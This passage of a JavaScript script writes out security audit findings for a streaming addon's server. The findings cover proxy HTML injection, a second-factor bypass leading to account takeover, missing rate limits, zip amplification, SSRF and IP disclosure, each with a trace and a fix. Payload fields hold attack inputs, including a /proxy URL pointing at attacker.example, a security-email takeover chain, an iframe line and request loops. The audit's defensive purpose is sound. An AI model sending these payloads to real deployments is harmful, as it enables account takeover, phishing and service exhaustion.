  desc: 'The relay forwards upstream content-type verbatim; the html→mp2t override is path-scoped (/content/|.html|page-), so an attacker URL that avoids those substrings serves their own text/html from the addon\u2019s origin with no CSP on /proxy responses. localStorage carries no credentials (checked), so impact is origin-phishing + same-origin API calls (which still require per-request passwords).',
  root: 'forwardHeaders copies upstream content-type unconditionally; the CT override only fires for media-looking paths.',
  intended: 'Non-media upstream responses never render in the browser context of the deployment origin.',
  trace: [
    ['entrypoint', 'src/index.js', 1541, '/proxy', 'attacker selects their own upstream URL'],
    ['propagation', 'src/index.js', 2293, 'streaming relay', 'upstream content-type forwarded verbatim'],
    ['propagation', 'src/index.js', 2375, 'CT override', 'text/html → video/mp2t only for /content/|.html|page- paths'],
    ['sink', 'src/index.js', 310, 'CSP middleware', '/proxy responses carry no CSP; nosniff does not block an explicit text/html']
  ],
  evidence: [
    ['src/index.js', 2293, 'verbatim CT forwarding list'],
    ['src/index.js', 2375, 'path-scoped override'],
    ['public/configure.js', 2903, 'localStorage holds uuids/timestamps only — no direct credential theft']
  ],
  conditions: [['precondition', 'victim navigates to the attacker-crafted /proxy URL (phishing click)']],
  persp: 'Attacker hosts HTML+JS, crafts the /proxy link, phishes a click.',
  payloads: 'GET /proxy?url=https://attacker.example/x (served as text/html)',
  instructions: 'Open the crafted URL; observe attacker script running on the deployment origin.',
  observed: 'Source-verified CT forwarding; no browser test (no-network rule).',
  fix: 'Force non-media upstream responses to download: when the relayed CT is html-ish (or outside the media/subtitle allowlist) and the path is not a rewritten playlist, set application/octet-stream + Content-Disposition: attachment in both /proxy and /range-proxy relay paths.',
  likelihood: 'medium', likelihood_reason: 'Requires a victim click on a crafted link.',
  impact: 'medium', impact_reason: 'Script execution on the addon origin (indistinguishable phishing; same-origin API calls); no persisted credentials on the origin.',
  units: ['/proxy + /range-proxy — Injection']
}));

records.push(confirmed({
  fp: 'security-email-missing-gate|src/index.js@4946-4980|untrusted-factor-bypass',
  title: '/api/account/security-email omits the untrusted/addon-password gate its siblings enforce — uuid+password alone re-arms the reset path for untrusted accounts',
  desc: 'The route\u2019s own comment claims "addon password respected like /update", but the body has no isUUIDTrusted/ACCOUNT_ADDON_PASSWORD_SET branch (contrast /update, /library, /delete-user). For untrusted accounts the addon password is the second factor; this route accepts the first factor alone, enabling set-email → self-reset → owner lockout.',
  root: 'Missing gate branch in the route body.',
  intended: 'Route parity with /update\u2019s documented contract: untrusted accounts require the addon password for credential-state writes.',
  trace: [
    ['entrypoint', 'src/index.js', 4946, '/api/account/security-email', 'only isUuid + password → verifyUserGetConfigAndHash'],
    ['propagation', 'src/index.js', 4970, 'setSecurityEmail', 'attacker\u2019s email stored'],
    ['propagation', 'src/index.js', 4835, '/api/credential/reset email path', 'verifySecurityEmail now matches the attacker'],
    ['sink', 'src/index.js', 4843, 'resetAccountPassword', 'password rotated; response returns fresh encryptedPassword + installUrl']
  ],
  evidence: [
    ['src/index.js', 4937, 'comment claims parity with /update'],
    ['src/index.js', 4891, 'the gate /update enforces for the same principal'],
    ['src/utils/userStore.cjs', 872, 'setSecurityEmail writes unconditionally once called']
  ],
  conditions: [
    ['precondition', 'ACCOUNT_ADDON_PASSWORD enabled on the deployment (owner-observable; /api/config/addon-info requiresAddonPassword exposes the boolean)'],
    ['precondition', 'account is untrusted (created via /api/user) and attacker knows uuid+password']
  ],
  persp: 'Holder of a leaked uuid+password (untrusted account) completes takeover without the second factor.',
  payloads: 'POST /api/account/security-email {"uuid":..,"password":..,"securityEmail":"attacker@example"} then POST /api/credential/reset (email path).',
  instructions: 'Owner verifies requiresAddonPassword on prod; if set, the chain is live for untrusted accounts.',
  observed: 'Source-verified missing branch; deployment fact pending owner check.',
  fix: 'Add the /update trust/addon-password block to /api/account/security-email (route parity with its own documented contract).',
  likelihood: 'medium', likelihood_reason: 'Requires leaked uuid+password + the deployment flag.',
  impact: 'medium', impact_reason: 'Second-factor bypass → account takeover of untrusted accounts (owner lockout).',
  units: ['/api/credential/reset + /verify + is-trusted — Cryptography and secrets']
}));

records.push(confirmed({
  fp: 'resource-no-limiter-subtitle-file|src/index.js@3926|subtitles-surfaces-missing-rate-tiers',
  title: '/subtitles and /subtitle-file have no rate tiers; fileInflight grows unboundedly with forged unique refs; fget bypasses the per-host semaphore',
  desc: 'The operator\u2019s established bar for expensive anonymous resolution surfaces (/stream: 240/min per client + 1200 global) is absent on the subtitle surfaces. Each /subtitles request fans out to 8 provider searches + language probes; each distinct forged /subtitle-file ref mints an unbounded in-flight-map entry; fget calls fetchWithTimeout directly, bypassing queuedFetch\u2019s per-host Semaphore(50).',
  root: 'Missing mkTier on both routes + uncapped fileInflight Map.',
  intended: 'Subtitle surfaces carry the same tier doctrine as /stream, and the in-flight map is bounded like its fileCache sibling (400/64MB).',
  trace: [
    ['entrypoint', 'src/index.js', 3926, '/subtitle-file/:ref', 'attacker-minted base64url JSON ref; only top-level p validated; untiered (twin surface /subtitles :3749 equally untiered)'],
    ['propagation', 'src/utils/subtitleProviders.js', 1631, 'materializeTrack', 'pairs from ref.a/ref.b/alts — children are raw attacker JSON'],
    ['propagation', 'src/utils/subtitleProviders.js', 1764, 'fileInflight.set', 'Map unbounded (fileCache right above it IS capped 400/64MB)'],
    ['propagation', 'src/utils/subtitleProviders.js', 456, 'fget', 'direct fetchWithTimeout — bypasses the per-host Semaphore(50)'],
    ['sink', 'src/utils/subtitleProviders.js', 1538, 'downloadBytes', 'each leaf issues a real allowlisted-host fetch (uncapped body) — sockets + memory + upstream cost']
  ],
  evidence: [
    ['src/index.js', 1092, '/stream tiers — the intended baseline'],
    ['src/utils/subtitleProviders.js', 1516, 'fileInflight declared uncapped']
  ],
  conditions: [['precondition', 'parallel anonymous requests with distinct refs/ids']],
  persp: 'Anonymous client loops forged refs in parallel.',
  payloads: 'GET /subtitle-file/<distinct forged refs> × N parallel',
  instructions: 'Watch sockets/RSS during the loop.',
  observed: 'Source-verified registrations and map declarations.',
  fix: 'Add per-client+global mkTier to /subtitles and /subtitle-file (suggest 60/min per client + 300/min global); FIFO-cap fileInflight at 200.',
  likelihood: 'high', likelihood_reason: 'No preconditions.',
  impact: 'medium', impact_reason: 'Upstream quota burn + memory/socket growth; asymmetric with the rate-limited /stream surface.',
  units: ['/subtitles + /subtitle-file — Feature abuse and data leakage']
}));

records.push(confirmed({
  fp: 'db-query-amplification|src/index.js@433-450|public-uploads-negcache-turso-flood',
  title: 'GET /public/uploads/:name has no tier and no negative cache — every miss is one Turso query on the SHARED account store',
  desc: 'A trivial name-loop drives unbounded DB reads queuing on the single multiplexed libSQL connection shared with account login/saves; the write-through seeder re-reads/re-inserts up to 20MB blobs per memo window (memo clears at 1000).',
  root: 'DB-fallback route performs getUpload per request with no tier and no negative-result memoization; seeder memo clears periodically.',
  intended: 'Missing-upload lookups are negatively cached and the route is tiered like every other public surface.',
  trace: [
    ['entrypoint', 'src/index.js', 433, '/public/uploads/:name DB fallback', 'no tier'],
    ['propagation', 'src/index.js', 413, 'seeder', 'readFileSync ≤20MB + re-INSERT per memo window (memo clears at 1000)'],
    ['sink', 'src/utils/userStore.cjs', 698, 'getUpload', 'SELECT per request on the shared account store; misses never cached']
  ],
  evidence: [
    ['src/utils/userStore.cjs', 700, 'no negative cache in getUpload'],
    ['src/index.js', 409, 'uploadSeedMemo.clear() at 1000 enables re-seed cycles']
  ],
  conditions: [['precondition', 'no tier on the route; Turso quota behavior external (mechanism is source-visible)']],
  persp: 'Anonymous name-loop (aaa1.png … aaaN.png).',
  payloads: 'GET /public/uploads/aaa<N>.png at 50 rps',
  instructions: 'Watch account-operation latency during the loop.',
  observed: 'Source-verified; quota impact depends on the provider plan (external).',
  fix: 'Add a 60s negative memo for DB misses and a per-client mkTier (120/min) on the uploads route; skip re-seed unless the row is actually missing.',
  likelihood: 'high', likelihood_reason: 'Trivial to script, no preconditions.',
  impact: 'medium', impact_reason: 'Latency degradation of the shared store serving logins/saves.',
  units: ['/api/upload + /public/uploads — Resource and file handling']
}));

records.push(confirmed({
  fp: 'buffer-before-limit|src/index.js@5427-5462|upload-raw-buffer-before-limiter',
  title: 'POST /api/upload buffers up to 20MB per request BEFORE its limiter runs; no aggregate byte cap on durable storage',
  desc: 'express.raw precedes the in-handler 30/10min check, so 429\u2019d requests still pay full buffering; ~20-25 concurrent 20MB uploads ≈ transient 400-500MB on the 512MB tier; saveUpload persists every accepted body with only age-based retention (fill RATE uncapped).',
  root: 'Limiter positioned after body parsing; no aggregate byte budget in the store.',
  intended: 'The limiter runs before body buffering; durable bytes are bounded per key per window.',
  trace: [
    ['entrypoint', 'src/index.js', 5427, '/api/upload', 'express.raw({limit:"20mb"}) parses first'],
    ['propagation', 'src/index.js', 5432, 'handler', 'per-key 30/10min check runs after the allocation'],
    ['sink', 'src/utils/userStore.cjs', 691, 'saveUpload', 'INSERT 20MB BYTEA, no aggregate cap']
  ],
  evidence: [
    ['src/index.js', 5427, 'middleware ordering'],
    ['src/utils/userStore.cjs', 711, 'retention bounds age only']
  ],
  conditions: [['precondition', '~400-500Mbps sustained for the OOM shape; Turso quota/disk size external']],
  persp: 'Concurrent 20MB uploads from one or few clients.',
  payloads: 'POST /api/upload × 25 concurrent 20MB bodies',
  instructions: 'Watch RSS via /health during the burst.',
  observed: 'Source-verified ordering; no live test (no-network rule).',
  fix: 'Mount the upload limiter middleware BEFORE express.raw; add a per-key byte/day guard in saveUpload.',
  likelihood: 'medium', likelihood_reason: 'Sustained bandwidth required.',
  impact: 'medium', impact_reason: 'Transient OOM + storage fill; account-store degradation if quota blows.',
  units: ['/api/upload + /public/uploads — Resource and file handling']
}));

records.push(confirmed({
  fp: 'regex-contract-mismatch|src/index.js@403-450|uploads-name-regex-underscores-break-durability',
  title: 'UPLOADS_NAME_RE rejects underscore filenames the upload API itself generates — "durable" upload URLs 404 after the disk wipe the durability layer exists for',
  desc: 'The /api/upload name builder preserves underscores ([^a-z0-9._-]+ → "-") while the serving regex class [a-z0-9.-] excludes them — DB fallback 404s underscore names despite the row existing.',
  root: 'Generator charset and serving regex diverge.',
  intended: 'Every name the API mints passes the serving regex (Task-195 durability contract).',
  trace: [
    ['entrypoint', 'src/index.js', 5444, '/api/upload name builder', 'underscores preserved'],
    ['sink', 'src/index.js', 435, 'DB fallback', 'regex miss → 404 before the DB is consulted']
  ],
  evidence: [
    ['src/index.js', 403, 'UPLOADS_NAME_RE without _'],
    ['src/index.js', 5444, 'sanitizer charset includes _']
  ],
  conditions: [['precondition', 'upload whose original filename contains "_" (common) + a Render redeploy wiping the disk']],
  persp: 'Ordinary user uploads screenshot_2024.png; after the next deploy the URL dies.',
  payloads: 'POST /api/upload with filename "my_file.png" → GET /public/uploads/<…>_… after redeploy',
  instructions: 'Upload, redeploy, fetch.',
  observed: 'Local regex test: UPLOADS_NAME_RE.test("a0-._b.webp") = false while the sanitizer emits the name unchanged; traversal inputs all correctly rejected (regex sound).',
  fix: 'Add "_" to the UPLOADS_NAME_RE character class.',
  likelihood: 'high', likelihood_reason: 'Common filenames + routine redeploys.',
  impact: 'low', impact_reason: 'Availability/correctness of user-uploaded assets, not a boundary crossing.',
  units: ['/api/upload + /public/uploads — Resource and file handling']
}));

records.push(confirmed({
  fp: 'data-leakage|src/index.js@3669-3707|status-data-egress-ip-disclosure',
  title: 'Orphaned /status/data endpoint discloses the deployment\u2019s public egress IP, rotation count and precise uptime to anonymous callers; no shipped UI consumes it',
  desc: 'public/status.html and the dashboard read /api/status only; /status/data is a dead surface that still exposes server.ip/ipSince/ipChanges/uptimeH.',
  root: 'Route retained after the UI moved to /api/status.',
  intended: 'Infrastructure telemetry is not exposed anonymously on unused surfaces.',
  trace: [
    ['entrypoint', 'src/index.js', 3671, '/status/data', 'anonymous'],
    ['propagation', 'src/utils/EgressWatch.js', 229, 'summary', 'ip/ipSince/ipChanges exposed'],
    ['sink', 'src/index.js', 3698, 'response', 'res.json({... server: { ip ... }})']
  ],
  evidence: [
    ['public/status.html', 836, 'the status page fetches /api/status only'],
    ['public/configure.js', 2155, 'dashboard likewise']
  ],
  conditions: [['precondition', 'none (egress-watch enabled by default)']],
  persp: 'Anonymous GET /status/data.',
  payloads: 'GET /status/data',
  instructions: 'Read server.ip from the JSON.',
  observed: 'Source-verified; grep confirms zero consumers in public/.',
  fix: 'Strip server.ip/ipChanges/ipSince from /status/data (keep uptimeH) — or delete the route.',
  likelihood: 'high', likelihood_reason: 'One GET.',
  impact: 'low', impact_reason: 'Non-secret infrastructure disclosure (corroboration aid for targeted abuse).',
  units: ['/status + /api/status — Feature abuse and data leakage']
}));

records.push(confirmed({
  fp: 'feature-abuse|src/index.js@4013-4031|status-refresh-spoofable-origin',
  title: '/api/status/refresh same-origin guard is Origin-header equality only — scripted clients force continuous 5-worker probe sweeps; no rate tier, no cooldown',
  desc: 'Origin is attacker-settable outside browsers, so the Task-252 gate cannot stop scripts; single-flight bounds concurrency but a loop keeps a forced sweep at 100% duty cycle (~2,000+ upstream fetches/hour) and starves the background monitor.',
  root: 'Origin-equality check used as an anti-abuse control; no tier or cooldown.',
  intended: 'Forced sweeps are rate-bounded and cooldown-gated; the Origin check is documented as CSRF-only.',
  trace: [
    ['entrypoint', 'src/index.js', 4019, '/api/status/refresh', 'curl POST with Origin: <own host> passes originOk'],
    ['propagation', 'src/index.js', 4028, 'requestForcedSweep', 'sweep starts'],
    ['sink', 'src/utils/SourceMonitor.js', 385, 'single-flight', 're-startable immediately after each sweep completes']
  ],
  evidence: [
    ['src/index.js', 4014, 'comment claims the fix stops "any scripted client" — it cannot'],
    ['src/utils/SourceMonitor.js', 385, 'forcedRunning dedup bounds concurrency, not duty cycle']
  ],
  conditions: [['precondition', 'non-browser client']],
  persp: 'One curl loop.',
  payloads: 'POST /api/status/refresh (Origin: https://<this host>) every ~2min.',
  instructions: 'Observe upstream probe rates in logs.',
  observed: 'Local origin-guard one-liner: spoofed same-value pair passes.',
  fix: 'Add a small mkTier (6/min per client) and a 3-minute cooldown between forced sweeps.',
  likelihood: 'high', likelihood_reason: 'Trivial to script.',
  impact: 'low', impact_reason: 'Upstream load + telemetry degradation; bounded by single-flight.',
  units: ['/status + /api/status — Feature abuse and data leakage']
}));

records.push(confirmed({
  fp: 'detached-uncached-scan|src/index.js@3566-3664|debug-source-bypass-cache-detached',
  title: '/debug/source/:sourceId bypasses the per-title cache and its 35s race leaves the scan running detached — 90/min per client of uncached, discarded upstream sweeps',
  desc: 'The route calls handleInternal directly (cache bypass), races it with a 35s timer that never cancels the loser, and discards the result — within the /debug tier this is still ~5x the per-source cost of /stream with zero cache value.',
  root: 'Deliberate cache bypass + no cancellation of the losing promise.',
  intended: 'Concurrent/lost probes share one scan (single-flight) or are cancelled.',
  trace: [
    ['entrypoint', 'src/index.js', 3612, '/debug/source handler', 'debugLogStorage.run(handleInternal) — cache bypass'],
    ['propagation', 'src/index.js', 3614, 'Promise.race', '35s timer; loser never cancelled, result discarded'],
    ['sink', 'src/index.js', 3621, '?wait=N', 'extends per-connection lifetime up to 15s']
  ],
  evidence: [
    ['src/index.js', 3610, '"bypass the cache" comment'],
    ['src/index.js', 3614, 'race without cancellation']
  ],
  conditions: [['precondition', 'within the /debug tier (90/min per client)']],
  persp: 'Sustained /debug/source loop.',
  payloads: 'GET /debug/source/<id>?type=movie&id=tt1375666 looped.',
  instructions: 'Count upstream fetches in logs.',
  observed: 'Source-verified race/cancellation semantics.',
  fix: 'Keep a small single-flight map per (sourceId,type,id) with a 60s TTL so concurrent/lost probes share one scan.',
  likelihood: 'medium', likelihood_reason: 'Tiered but cheap to sustain.',
  impact: 'low', impact_reason: 'Wasted upstream budget; bounded by the debug tier.',
  units: ['/debug/* — Feature abuse and data leakage']
}));

records.push(confirmed({
  fp: 'hardening-ui-redress|src/index.js@5464|upload-page-no-csp-no-frameguard',
  title: '/upload is the only HTML surface excluded from the isHtmlSurface middleware — no CSP, no X-Frame-Options',
  desc: 'The page is sink-free (textContent-only) so impact is framing + missing defense-in-depth on an origin that holds account sessions; informational per the sink census.',
  root: "'/upload' missing from isHtmlSurface.",
  intended: 'Every HTML surface carries the frame/CSP baseline.',
  trace: [
    ['entrypoint', 'src/index.js', 310, 'isHtmlSurface middleware', "'/upload' not matched"],
    ['sink', 'src/index.js', 5464, '/upload route', 'sends upload.html with no CSP/XFO of its own']
  ],
  evidence: [
    ['src/index.js', 312, 'XFO/CSP gated on isHtmlSurface'],
    ['public/upload.html', 162, 'page posts octet-stream; no script sinks']
  ],
  conditions: [['precondition', 'attacker frames the page (weak: upload is user-drag-driven)']],
  persp: 'Third-party embedder.',
  payloads: '<iframe src="https://host/upload">',
  instructions: 'Frame it and observe.',
  observed: 'Source-verified.',
  fix: "Add '/upload' to isHtmlSurface.",
  likelihood: 'medium', likelihood_reason: 'Trivial to embed.',
  impact: 'informational', impact_reason: 'No exploitable sink; hardening gap only.',
  units: ['configure.js cross-origin/storage — UI-redress']
}));

// ───────────────────────── NEEDS VALIDATION ─────────────────────────
records.push(needsValidation({
  fp: 'decompression-amplification|src/utils/subtitleText.js@441-459|subtitle-file-zip-aggregate-unzip',
  title: '/subtitle-file unzipSync caps each entry at 8MB but not the aggregate — a crafted zip on an allowlisted host amplifies ~1000:1 into memory synchronously',
  desc: 'fflate filter bounds per-entry originalSize only; all passing entries inflate at once. Verifier measured: 162KB zip (20×8MB entries) → 160MB resident, synchronous. Staging attacker bytes on an allowlisted host (wildcard *.jimaku.cc plausible) is the missing external fact.',
  root: 'No aggregate byte budget in extractSubtitleFromZip; the raw download feeding it is also uncapped (Fetcher finding).',
  trace: [
    ['entrypoint', 'src/index.js', 3926, '/subtitle-file/:ref', 'attacker-minted ref, untiered'],
    ['propagation', 'src/utils/subtitleProviders.js', 1556, 'bytesToVtt', 'PK magic → extractSubtitleFromZip'],
    ['sink', 'src/utils/subtitleText.js', 448, 'unzipSync filter', 'per-entry 8MB only — no aggregate; synchronous inflate']
  ],
  evidence: [
    ['src/utils/subtitleText.js', 449, 'filter checks f.originalSize per entry only'],
    ['src/utils/subtitleProviders.js', 1454, 'jimaku allowlist is wildcard-subdomain']
  ],
  blocker: 'Whether an attacker can stage attacker-chosen bytes on any ALLOWED_HOSTS origin today (jimaku.cc public-upload model is plausible but unproven from source).',
  blockerKind: 'external_fact',
  plan: 'Fix shipped regardless (1-2-line aggregate budget is behavior-neutral); owner may additionally verify staging by uploading a 3×8MB probe zip to a test jimaku entry and observing /health memoryMB.',
  units: ['/subtitles + /subtitle-file — Feature abuse and data leakage']
}));

records.push(needsValidation({
  fp: 'ssrf-unguarded-lang-verify|src/utils/subtitleProviders.js@1025+1218-1240|natsuki-probe-fetch-no-egress-guard',
  title: 'Subtitle language-verify probe fetches upstream-controlled URLs with no host allowlist and no egress guard (blind SSRF once natsuki responses are attacker-influenced)',
  desc: 'searchNatsuki accepts s.url verbatim (only the dead-domain string-replace) into ref.u; verifyCandidateLanguages then fetches it with no isPublicHttpUrl/assertPublicDns and no allowlist — in contrast to granite which validates at ref creation. Fetcher\u2019s initial hop has no privacy check (redirect hops only). Probe outcomes (≥512B keep/drop) are readable as an oracle in the picker.',
  root: 'Missing granite-style validation on the natsuki ref URL + missing initial-hop privacy check in the shared transport.',
  trace: [
    ['entrypoint', 'src/index.js', 3749, '/subtitles', 'anonymous; keyless natsuki layer answers every install'],
    ['propagation', 'src/utils/subtitleProviders.js', 1218, 'searchNatsuki', 's.url → fileUrl with only a hostname replace'],
    ['propagation', 'src/utils/subtitleProviders.js', 1240, 'verifyCandidateLanguages call', 'refs passed to the probe'],
    ['sink', 'src/utils/subtitleProviders.js', 1025, 'verify probe fetch', 'fetchWithTimeout(c.ref.u) with no guard of any kind']
  ],
  evidence: [
    ['src/utils/subtitleProviders.js', 1088, 'granite contrast: https + host-regex at ref creation'],
    ['src/utils/subtitleProviders.js', 1536, 'download path IS guarded (assertAllowedUrl) — only the probe bypasses'],
    ['src/utils/Fetcher.js', 171, 'no initial-hop privacy check']
  ],
  blocker: 'Whether natsuki.hls.lol\u2019s /subs responses can be attacker-influenced (compromise/rotation/echoed URLs) — external infrastructure fact.',
  blockerKind: 'external_fact',
  plan: 'Fix shipped regardless (granite-style validation at ref creation + isPublicHttpUrl at the probe sink is behavior-neutral for conforming URLs); no live probe needed.',
  units: ['subtitleProviders parsing — Injection']
}));

records.push(needsValidation({
  fp: 'email-sole-reset-factor|src/index.js@4745-4841|reset-factor-entropy',
  title: 'Security email is the sole user-facing reset factor — plain string match, no proof of ownership; /verify differentially enumerates uuid existence and email-set state',
  desc: 'The reset-email path grants takeover on knowledge of uuid+email. This design was EXPLICITLY user-ordered ("no password required for email address, just to verify") and is rate-limited (10/15min per real client, xff-walker keyed); recorded so the owner\u2019s acceptance is on file, not as a gate regression.',
  root: 'Design decision (user-ordered) rather than a code defect.',
  trace: [
    ['entrypoint', 'src/index.js', 4768, '/api/credential/reset/verify', '404/409/403/200 classes disclose existence + email-set state'],
    ['propagation', 'src/index.js', 4835, '/api/credential/reset email path', 'verdict.ok on the string match'],
    ['propagation', 'src/utils/userStore.cjs', 897, 'verifySecurityEmail', 'sha256+timingSafeEqual string match — no out-of-band proof'],
    ['sink', 'src/index.js', 4843, 'resetAccountPassword', 'password rotated on match']
  ],
  evidence: [
    ['src/index.js', 4735, 'response-class documentation acknowledging the taxonomy'],
    ['src/utils/userStore.cjs', 897, 'plain comparison — the ownership proof is the email string itself']
  ],
  blocker: 'Owner reaffirmation of the documented trade under the new audit context (mailing a single-use token would close it; collapsing the 404/409 split would reduce the oracle).',
  blockerKind: 'owner_decision',
  plan: 'No code change without a new user order; if desired later: mail a short-lived single-use token, or require a second knowledge factor, and collapse /verify\u2019s 404/409 classes.',
  units: ['/api/credential/reset — Cryptography and secrets']
}));

records.push(needsValidation({
  fp: 'version-entry-configless-skip|src/index.js@970|configless-version-no-heal',
  title: 'Version library entries lacking a config object skip both the bridge and the heal gate — an anonymous sid POST under such a version sid would stick permanently',
  desc: 'The current library route always writes config:{} minimum, so the state is only reachable via raw /save//update bodies (owner-password-gated) or pre-Task-234 rows; whether any production row is shaped that way is a DB fact.',
  root: 'if (version.config && typeof version.config === "object") skips seed AND re-align when config is absent.',
  trace: [
    ['entrypoint', 'src/index.js', 5341, 'POST /api/config/:sid', 'anonymous sid POST under a version sid whose library entry carries no config object'],
    ['propagation', 'src/index.js', 970, 'versionInstallMiddleware', 'config-less entry skips both seed AND re-align'],
    ['sink', 'src/index.js', 1005, 'rewrite', '/s<sid>/ serves whatever the store holds — including the anonymous POST']
  ],
  evidence: [['src/index.js', 970, 'the gate']],
  blocker: 'Whether any production user_configs.local_versions entry lacks a config object (bounded DB query on the owner\u2019s side).',
  blockerKind: 'deployment_fact',
  plan: 'If the owner confirms such rows exist (or as cheap hardening): treat missing version.config as storeUsable=false and re-align from inherited-empty.',
  units: ['accountTier routes — Business logic']
}));

records.push(needsValidation({
  fp: 'storage-accumulation|src/index.js@5427-5462|upload-durable-bytes-aggregate',
  title: 'Durable upload bytes accumulate in the operator\u2019s Turso DB at up to ~86GB/day per key with no aggregate cap (14-day retention bounds age, not volume)',
  desc: 'Mechanism source-visible (30 uploads/10min/key × 20MB × 144 windows, each a new row via ON CONFLICT on the random prefix); whether provider quota terminates accumulation before operator cost is a deployment fact.',
  root: 'saveUpload has no per-key or global byte budget.',
  trace: [
    ['entrypoint', 'src/index.js', 5427, 'POST /api/upload', 'anonymous upload; express.raw buffers first'],
    ['propagation', 'src/index.js', 5435, 'limiter', '30 per 10min per key is the only cap — runs after body parsing'],
    ['sink', 'src/utils/userStore.cjs', 691, 'saveUpload', 'every upload a new row; no aggregate cap (retention at :711 bounds age only)']
  ],
  evidence: [['src/utils/userStore.cjs', 711, 'UPLOAD_RETENTION_DAYS default 14 — age bound only']],
  blocker: 'Deployed Turso plan\u2019s storage quota and max-BLOB/row behavior (owner console check).',
  blockerKind: 'deployment_fact',
  plan: 'Per-key byte/day guard shipped with the buffer-before-limit fix; owner observes the Turso console quota under a bounded test batch if desired.',
  units: ['/api/upload + /public/uploads — Resource and file handling']
}));

records.push(needsValidation({
  fp: 'version-sid-bare-form-no-heal|src/index.js@550|s-form-skips-realign',
  title: 'Unverified version-sid writes persist for /s<sid> and bare /<sid> consumers — the Task-242 re-align runs only on /stremio/-prefixed hits',
  desc: 'segmentConfigMiddleware\u2019s isVersionSid arm resolves the store entry without the heal; consumers using the bare/s-form of a version sid (Task 244 documents the shape) can be served unverified poison until any /stremio/-form hit re-aligns the shared entry. Deferred deliberately: adding the heal here means owner-map + library lookups on the hottest path (every stream/subtitle request), and the verified-poison class (the dangerous variant) is closed by the owner-binding fix at the write route.',
  root: 'Heal logic lives only in versionInstallMiddleware (regex requires the /stremio/<uuid>-<slug> shape).',
  trace: [
    ['entrypoint', 'src/index.js', 5341, 'POST /api/config/:sid', 'anonymous unverified write lands under a version sid'],
    ['propagation', 'src/index.js', 550, 'segmentConfigMiddleware isVersionSid arm', 'resolves syncId directly — no re-align (heal lives only in versionInstallMiddleware :863)'],
    ['sink', 'src/index.js', 650, 'store hit', 'poisoned snapshot served to bare/s-form consumers']
  ],
  evidence: [
    ['src/index.js', 550, 'no heal on this arm'],
    ['src/index.js', 863, 're-align lives only in versionInstallMiddleware']
  ],
  blocker: 'Prevalence of bare/s-form version consumers (Task 244 says the shape exists; fleet behavior unknowable from source) + hot-path cost acceptance for the heal.',
  blockerKind: 'owner_decision',
  plan: 'Left deferred with the owner-binding write fix in place; if bare-form abuse is ever observed, cache a per-sid realign memo (TTL 60s) in the isVersionSid arm.',
  units: ['/stream + middleware — Access control']
}));

records.sort((a, b) => (a.fingerprint < b.fingerprint ? -1 : a.fingerprint > b.fingerprint ? 1 : 0));
fs.writeFileSync(OUT, JSON.stringify(records, null, 2));
console.log(`findings.json written: ${records.length} records (${records.filter(r => r.verdict === 'confirmed').length} confirmed, ${records.filter(r => r.verdict === 'needs_validation').length} needs_validation)`);
